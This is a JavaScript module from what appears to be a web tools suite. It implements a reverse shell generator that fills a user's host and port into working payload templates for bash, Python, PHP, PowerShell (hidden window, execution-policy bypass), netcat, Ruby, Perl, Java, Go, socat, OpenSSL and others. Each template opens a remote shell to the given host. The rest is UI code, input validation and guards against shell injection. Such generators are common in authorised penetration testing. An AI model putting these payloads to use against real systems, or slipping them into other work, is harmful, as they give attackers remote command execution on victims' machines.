/*
 * NaaB Tools — Modern Privacy-First Web Tools Suite
 * Copyright (c) 2026 NaaB Tech <tools@naabtech.ir>
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU Affero General Public License as published by
 * the Free Software Foundation, version 3 of the License.
 *
 * Additional terms under AGPLv3 Section 7 apply; see LEGAL/COPYRIGHT-POLICY.md
 *
 * SPDX-License-Identifier: AGPL-3.0-only
 */

/**
 * NaaB Tools — Reverse Shell Generator Tool Module
 */
import { $, toast, copyText, focusResult, isIPv4, isIPv6, isHostname } from '../core/utils.js';

export function initRevshellTool() {
  const rsGenBtn = $('rsGen');
  if (!rsGenBtn) return;
  const rsCopyBtn = $('rsCopy');

  function isCopyableCommand() {
    const out = $('rsOutput');
    if (!out) return false;
    const v = out.textContent || '';
    return !!v && !out.classList.contains('empty') && !/^Error:/.test(v.trim()) && !/^# NOTE: classic (perl|lua)/i.test(v.trim());
  }
  // Snapshot of the inputs the displayed command was generated from; any
  // later edit marks it stale (note + Copy disabled) until regenerated,
  // so a command for the old target is never copied as the new one.
  let rsLastSnapshot = null;
  let rsStale = false;
  function syncRsCopy() {
    if (rsCopyBtn) rsCopyBtn.disabled = rsStale || !isCopyableCommand();
  }
  function setRsStale(stale) {
    rsStale = !!stale;
    const note = $('rsStale');
    if (note) note.classList.toggle('is-hidden', !rsStale);
    const out = $('rsOutput');
    if (out) out.classList.toggle('is-stale', rsStale);
    syncRsCopy();
  }
  function syncRsStale() {
    if (!rsLastSnapshot) { setRsStale(false); return; }
    const cur = { lang: $('rsLang')?.value || '', ip: ($('rsIp')?.value || '').trim(), port: ($('rsPort')?.value || '').trim() };
    const out = $('rsOutput');
    const changed = cur.lang !== rsLastSnapshot.lang || cur.ip !== rsLastSnapshot.ip || cur.port !== rsLastSnapshot.port;
    setRsStale(changed && !!out && !out.classList.contains('empty'));
  }

  const isIpv6Target = (ip) => isIPv6(ip);

  const ipv6Note = (ip) => isIpv6Target(ip)
    ? '# NOTE: /dev/tcp and classic one-liners are often IPv4-only — prefer python/socat (IPv6-ready) for this target.\n'
    : '';
  // Defense-in-depth: validators already forbid whitespace/quotes/metachars, but
  // assert again at generation time so a future validator relaxation cannot turn
  // into shell-string injection (all templates interpolate ip/port unescaped).
  const assertSafeShellArgs = (ip, port) => {
    if (!/^[A-Za-z0-9.:_%-]+$/.test(ip) || !/^\d+$/.test(port)) throw new Error('Unsafe target/port');
  };
  // RFC 6874 URI form fe80::1%25eth0: socket/shell APIs expect the literal
  // zone form fe80::1%eth0 — emitting %25 verbatim makes every template look
  // for an interface literally named "%25eth0". Decode the zone (the part
  // after the first %25) as percent-encoding, then re-join with '%'.
  const normalizeShellTarget = (ip) => {
    // Non-greedy: the FIRST %25 is the zone delimiter (RFC 6874); a zone
    // legitimately containing an encoded %25 later must not become the split.
    const m = /^(.*?)%25(.*)$/i.exec(ip);
    if (!m) return ip;
    let zone = m[2];
    try { zone = decodeURIComponent(zone); } catch { /* keep raw zone text */ }
    return `${m[1]}%${zone}`;
  };
  const rsTemplates = {
    bash: (ip, p) => `${ipv6Note(ip)}bash -i >& /dev/tcp/${ip}/${p} 0>&1`,
    python: (ip, p) => `python3 -c 'import socket,subprocess,os;s=socket.create_connection(("${ip}",${p}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`,
    php: (ip, p) => `php -r '$sock=fsockopen("${isIpv6Target(ip) ? `[${ip}]` : ip}",${p});$proc=proc_open("/bin/sh -i", array(0=>$sock, 1=>$sock, 2=>$sock), $pipes);'`,
    powershell: (ip, p) => `powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$client = New-Object System.Net.Sockets.TCPClient('${ip}',${p});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`,
    netcat: (ip, p) => isIpv6Target(ip) ? `nc -6 -e /bin/sh ${ip} ${p}\n# Alt (no -e): rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc -6 ${ip} ${p} >/tmp/f` : `nc -e /bin/sh ${ip} ${p}\n# Alt (no -e): rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${ip} ${p} >/tmp/f`,
    ruby: (ip, p) => `ruby -rsocket -e 'exit if fork;c=TCPSocket.new("${ip}","${p}");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read} end'`,
    perl: (ip, p) => isIpv6Target(ip)
      ? `# NOTE: classic perl PF_INET payload below is IPv4-only — use socat/nc -6 or python for IPv6:\n# perl -e 'use Socket;...' (IPv4 only, target was IPv6 ${ip})`
      : `perl -e 'use Socket;$i="${ip}";$p=${p};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
    nodejs: (ip, p) => `${ipv6Note(ip)}node -e 'require("child_process").exec("bash -i >& /dev/tcp/${ip}/${p} 0>&1")'`,
    java: (ip, p) => `# Save as R.java, then: javac R.java && java R\nimport java.io.*;import java.net.*;public class R{public static void main(String[] a)throws Exception{Socket s=new Socket("${ip}",${p});Process p=Runtime.getRuntime().exec("/bin/sh -i");new Thread(()->{try{InputStream is=s.getInputStream();OutputStream os=p.getOutputStream();int c;while((c=is.read())>=0)os.write(c);os.flush();}catch(Exception e){}}).start();InputStream pi=p.getInputStream();OutputStream os=s.getOutputStream();int c;while((c=pi.read())>=0)os.write(c);os.flush();}}`,
    lua: (ip, p) => isIpv6Target(ip)
      ? `# NOTE: classic lua socket.tcp payload below is IPv4-only — use socat/nc -6 or python for IPv6:\n# lua -e 'require("socket")...' (IPv4 only, target was IPv6 ${ip})`
      : `lua -e 'require("socket");require("os");local s=socket.tcp();s:connect("${ip}",${p});local t={client=s};local f=(loadstring or load)("local t=...;while true do local x=t.client:receive();if x==nil then break end;local p=io.popen(x);local o=p:read("*a");t.client:send(o);end");f(t)'`,
    socat: (ip, p) => `socat ${isIpv6Target(ip) ? `TCP6:[${ip}]:${p}` : `TCP:${ip}:${p}`} EXEC:'bash -li',pty,stderr,setsid,sigint,sane`,
    busybox: (ip, p) => isIpv6Target(ip) ? `busybox nc -6 ${ip} ${p} -e /bin/sh` : `busybox nc ${ip} ${p} -e /bin/sh`,
    openssl: (ip, p) => `# On attacker: openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes\n#   openssl s_server -quiet -key key.pem -cert cert.pem -port ${p}\n# On target:\nopenssl s_client -quiet -connect ${isIpv6Target(ip) ? `[${ip}]:${p}` : `${ip}:${p}`} | /bin/bash 2>&1 | openssl s_client -quiet -connect ${isIpv6Target(ip) ? `[${ip}]:${p}` : `${ip}:${p}`}`,
    golang: (ip, p) => `echo 'package main;import("os/exec";"net");func main(){c,_:=net.Dial("tcp","${isIpv6Target(ip) ? `[${ip}]:${p}` : `${ip}:${p}`}");cmd:=exec.Command("/bin/sh","-i");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/r.go && go run /tmp/r.go`,
    zsh: (ip, p) => `zsh -c 'zmodload zsh/net/tcp;ztcp ${ip} ${p};exec 0<&$REPLY 1>&$REPLY 2>&$REPLY;/bin/sh -i'`,
    mkfifo: (ip, p) => `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${isIpv6Target(ip) ? `-6 ${ip}` : `${ip}`} ${p} >/tmp/f`,
  };

  function isValidTarget(v) {
    if (!v || /\s/.test(v)) return false;
    // Strict hostname here (not isDomain): "_" service labels (_dmarc) and
    // Unicode IDN are valid DNS query names for ipdns, but never shell targets.
    return isIPv4(v) || isIPv6(v) || isHostname(v);
  }

  function validPort(v) {
    const n = parseInt(v, 10);
    return Number.isFinite(n) && n > 0 && n <= 65535 && String(n) === v;
  }

  rsGenBtn.addEventListener('click', () => {
    const langEl = $('rsLang');
    const ipEl = $('rsIp');
    const portEl = $('rsPort');
    const out = $('rsOutput');
    if (!langEl || !ipEl || !portEl || !out) return;
    const lang = langEl.value;
    const ipRaw = ipEl.value.trim();
    const portRaw = portEl.value.trim();
    const fail = (msg, focusEl) => {
      rsLastSnapshot = null;
      setRsStale(false);
      out.textContent = msg;
      // Keep the message visible but marked non-copyable (see rsCopy guard below)
      out.classList.add('empty');
      syncRsCopy();
      if (focusEl) focusEl.focus();
    };
    if (!ipRaw) {
      fail('Error: Enter a target IP or hostname (e.g. 10.0.0.1).', $('rsIp'));
      return;
    }
    if (!portRaw) {
      fail('Error: Enter a port 1-65535 (e.g. 4444).', $('rsPort'));
      return;
    }
    const ip = normalizeShellTarget(ipRaw);
    const port = portRaw;
    if (!isValidTarget(ip)) {
      fail('Error: Invalid target. Use a valid IPv4 (10.0.0.1), IPv6 (::1), or hostname (attacker.example.com).');
      return;
    }
    if (!validPort(port)) {
      fail('Error: Invalid port. Must be 1-65535.');
      return;
    }
    const tpl = Object.prototype.hasOwnProperty.call(rsTemplates, lang) ? rsTemplates[lang] : undefined;
    if (typeof tpl !== 'function') {
      fail('Error: Unknown language selected.');
      return;
    }
    try { assertSafeShellArgs(ip, port); } catch {
      fail('Error: Invalid characters in target or port.');
      return;
    }
    out.textContent = tpl(ip, port);
    out.classList.remove('empty');
    rsLastSnapshot = { lang, ip: ipRaw, port: portRaw };
    setRsStale(false);
    // Perl/Lua have no IPv6 payload (advisory NOTE only) — keep it visible
    // but marked empty so Copy guards refuse it like an error.
    if ((lang === 'perl' || lang === 'lua') && isIpv6Target(ip)) out.classList.add('empty');
    syncRsCopy();
    focusResult(out);
  });

  if ($('rsCopy')) {
    $('rsCopy').addEventListener('click', async () => {
      const out = $('rsOutput');
      const v = out.textContent;
      // Never copy placeholders or error text — both carry the 'empty' marker,
      // and the prefix check guards text injected before this fix or by hand.
      // Perl/Lua on IPv6 have no real payload (advisory NOTE only) — not copyable either.
      if (rsStale || !v || out.classList.contains('empty') || /^Error:/.test(v.trim()) || /^# NOTE: classic (perl|lua)/i.test(v.trim())) {
        // Check the IPv6 advisory first: it also carries the 'empty' marker,
        // so testing empty first made this specific message unreachable and
        // told users there was nothing to copy at all.
        toast(/^# NOTE: classic (perl|lua)/i.test(v.trim())
          ? 'No IPv6 payload for this language — switch to python/socat'
          : 'Nothing to copy — generate a valid command first');
        return;
      }
      const ok = await copyText(v);
      toast(ok ? 'Copied!' : 'Copy failed');
    });
  }

  ['rsLang', 'rsIp', 'rsPort'].forEach((id) => {
    const el = $(id);
    if (el) {
      el.addEventListener('input', syncRsStale);
      el.addEventListener('change', syncRsStale);
    }
  });

  ['rsIp', 'rsPort'].forEach((id) => {
    const el = $(id);
    if (el) {
      el.addEventListener('keydown', (e) => {
        if (e.key === 'Enter') {
          e.preventDefault();
          rsGenBtn.click();
        }
      });
    }
  });

  // NOTE: intentionally no auto-generate on load — output appears only
  // after the user picks a language/target and clicks Generate.
  syncRsCopy();
}
